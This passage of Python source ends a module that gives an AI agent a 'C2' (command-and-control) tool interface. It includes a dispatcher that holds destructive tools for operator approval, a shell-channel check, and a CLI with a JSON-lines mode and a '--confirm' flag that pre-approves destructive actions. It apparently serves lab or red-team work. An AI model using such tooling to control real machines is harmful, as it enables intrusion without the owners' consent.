    if t.destructive and not args.pop("confirm", False) and not confirm:
        return {"status": "needs_confirmation",
                "message": f"{name} mutates the target. Re-run with confirm=true "
                           f"only after the human operator approves it."}
    if t.needs == "shell" and _shell is None:
        return {"status": "error", "message": f"{name} requires an open shell channel — call shell_open first"}
    try:
        return t.fn(**args)
    except TypeError as exc:
        return {"status": "error", "message": f"Bad arguments for {name}: {exc}", "params": t.params}
    except Exception as exc:  # noqa: BLE001 — the agent must always get a parseable answer
        return {"status": "error", "message": f"{type(exc).__name__}: {exc}"}


# ──────────────────────────────────────────────────────────────────────
# Standalone operation
# ──────────────────────────────────────────────────────────────────────

def main():
    ap = argparse.ArgumentParser(description="One-shot / JSON-lines access to the C2 tool layer.")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=4444)
    ap.add_argument("--token", default=os.environ.get("C2_AUTH_TOKEN", "labtoken"))
    ap.add_argument("--tls", action="store_true")
    ap.add_argument("--ca-cert", default=None)
    ap.add_argument("--list", action="store_true", help="print the tool catalog and exit")
    ap.add_argument("--repl", action="store_true",
                    help="JSON-lines mode: read {tool,args,confirm} per line, print one JSON result per line")
    ap.add_argument("--confirm", action="store_true", help="pre-approve destructive tools")
    ap.add_argument("tool_name", nargs="?")
    ap.add_argument("tool_args", nargs="?", default="{}")
    args = ap.parse_args()

    if args.list:
        print(json.dumps(tool_catalog(), indent=2))
        return

    connect(args.host, args.port, args.token, args.tls, args.ca_cert)

    if args.repl:
        for line in sys.stdin:
            line = line.strip()
            if not line:
                continue
            try:
                req = json.loads(line)
                result = run_tool(req["tool"], req.get("args"), confirm=req.get("confirm", args.confirm))
            except Exception as exc:  # keep the pipe alive
                result = {"status": "error", "message": str(exc)}
            sys.stdout.write(json.dumps(result, default=str) + "\n")
            sys.stdout.flush()
        disconnect()
        return

    if not args.tool_name:
        ap.error("give a tool name, or --list, or --repl")
    result = run_tool(args.tool_name, json.loads(args.tool_args), confirm=args.confirm)
    print(json.dumps(result, indent=2, default=str))
    disconnect()


if __name__ == "__main__":
    main()
